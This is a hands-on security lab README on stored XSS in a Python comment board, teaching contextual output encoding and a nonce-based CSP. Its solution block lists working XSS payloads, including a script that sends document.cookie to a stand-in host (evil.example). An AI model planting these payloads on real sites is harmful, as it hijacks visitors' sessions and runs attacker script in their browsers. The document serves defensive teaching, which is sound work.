# Lab 08.1 — Stored XSS in a comment board

**Difficulty:** ★★☆☆☆ · **Time:** 45–60 min · **Port:** 19081 · **Deps:** stdlib

## Goal
A comment board stores `author` and `text` and renders them with f-strings into two output contexts: HTML element content and a double-quoted `title="..."` attribute. Plant payloads that will run in **every visitor's** browser, then fix the rendering with contextual output encoding, adding a nonce-based CSP as a second layer.

No browser is needed. `exploit/html_exec_check.py` tokenizes the rendered HTML, finds script-execution sinks that contain your marker (`<script>` bodies, `on*` handlers, `javascript:` URLs, `srcdoc`), and applies the page's CSP to decide whether each would actually execute.

## Setup
```bash
cd modules/08-client-side/labs/stored-xss-comments
python3 vulnerable/server.py 19081 &
curl -s -X POST localhost:19081/comment --data-urlencode 'author=bob' --data-urlencode 'text=<b>hi</b>'
curl -s localhost:19081/ | grep -A1 bob
```

## Steps
1. Identify each output context in `render()`. For each one, write down which characters let you escape it: element content (`<`), double-quoted attribute (`"`), URL attribute (`javascript:`).
2. Write a payload for each context. In the attribute context, try both staying inside the tag (`" onmouseover="...`) and breaking out of it (`"><svg onload=...>`).
3. Patch with encoding *at output time*. Check that a legitimate comment containing `<3`, `&` and quotes still displays correctly.
4. Add a CSP and verify, with the checker, that even unescaped `<script>` and `onerror` would be blocked. Temporarily remove the escaping to see it.
5. Run `bash test.sh`.

<details><summary>Hint 1</summary>
Stored XSS executes in the origin of the site for whoever views the page, including admins. The classic proof is <code>alert(document.domain)</code>. Real payloads call internal APIs as the victim, or (when cookies aren't HttpOnly) read <code>document.cookie</code>.
</details>

<details><summary>Hint 2</summary>
<code>html.escape(s, quote=True)</code> encodes <code>&amp; &lt; &gt; " '</code>. That is enough for element content and for <em>quoted</em> attributes. It is <em>not</em> enough for <code>href="{url}"</code>, because <code>javascript:alert(1)</code> contains none of those characters. URL contexts need scheme validation.
</details>

## Solution
**Full walkthrough: [SOLUTION.md](SOLUTION.md)**

<details><summary>Show the solution</summary>

Payloads (see `exploit/exploit.py`):
```
text   = <script>fetch('//evil.example/c?'+document.cookie)</script>
text   = <img src=x onerror="alert(1)">
author = " onmouseover="alert(1)" x="
author = "><svg onload=alert(1)>
text   = <a href="javascript:alert(1)">click</a>
```
Patch (`patched/server.py`):
```python
e = lambda s: html.escape(s, quote=True)
f'<span class="author" title="{e(c["author"])}">{e(c["author"])}</span><p class="text">{e(c["text"])}</p>'
# + header
Content-Security-Policy: script-src 'nonce-<random per response>' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```
</details>

## Why the patch works
After encoding, `<` becomes `&lt;` and `"` becomes `&quot;`. The HTML tokenizer then emits them as *character data* inside the text node or attribute value. They can never start a tag or end an attribute, so the payload is displayed, not parsed. The `javascript:` link is also neutralised, because its `<a ...>` tag is now text. The CSP is an independent second barrier: inline scripts without the per-response nonce, and *all* inline event handlers, are refused by the browser.

**Not covered:** contexts other than "HTML text" and "quoted attribute". A user-supplied URL rendered as a real `href` needs a scheme allowlist (`http`, `https`, `mailto`). Data placed inside `<script>` needs JSON encoding plus escaping of `<`. CSS contexts need their own escaping. DOM XSS (client-side sinks like `innerHTML`) isn't affected by server-side encoding; see the chapter for Trusted Types.

## Detection idea
- CSP `report-to` violations for `script-src-elem`/`script-src-attr` on the comment page: a burst of reports means someone is trying payloads.
- Store-time logging (not blocking) of comments matching `<script`, `on\w+=`, `javascript:` as a threat signal.
- A DAST check that posts a unique marker payload and inspects the rendered page, which is exactly what this lab's checker does.

## Stretch goals
1. Add a "website" field rendered as `<a href="{url}">`, exploit it with `javascript:`, and fix it with a scheme allowlist.
2. Add Markdown rendering and sanitize its HTML output with an allowlist sanitizer (`nh3`/`bleach` in Python, DOMPurify in JS). Try mXSS-style payloads.
3. Make the comment page render server data into `<script>var data = {...}</script>` and break out with `</script><script>`. Fix with `json.dumps(...).replace("<", "\\u003c")`.
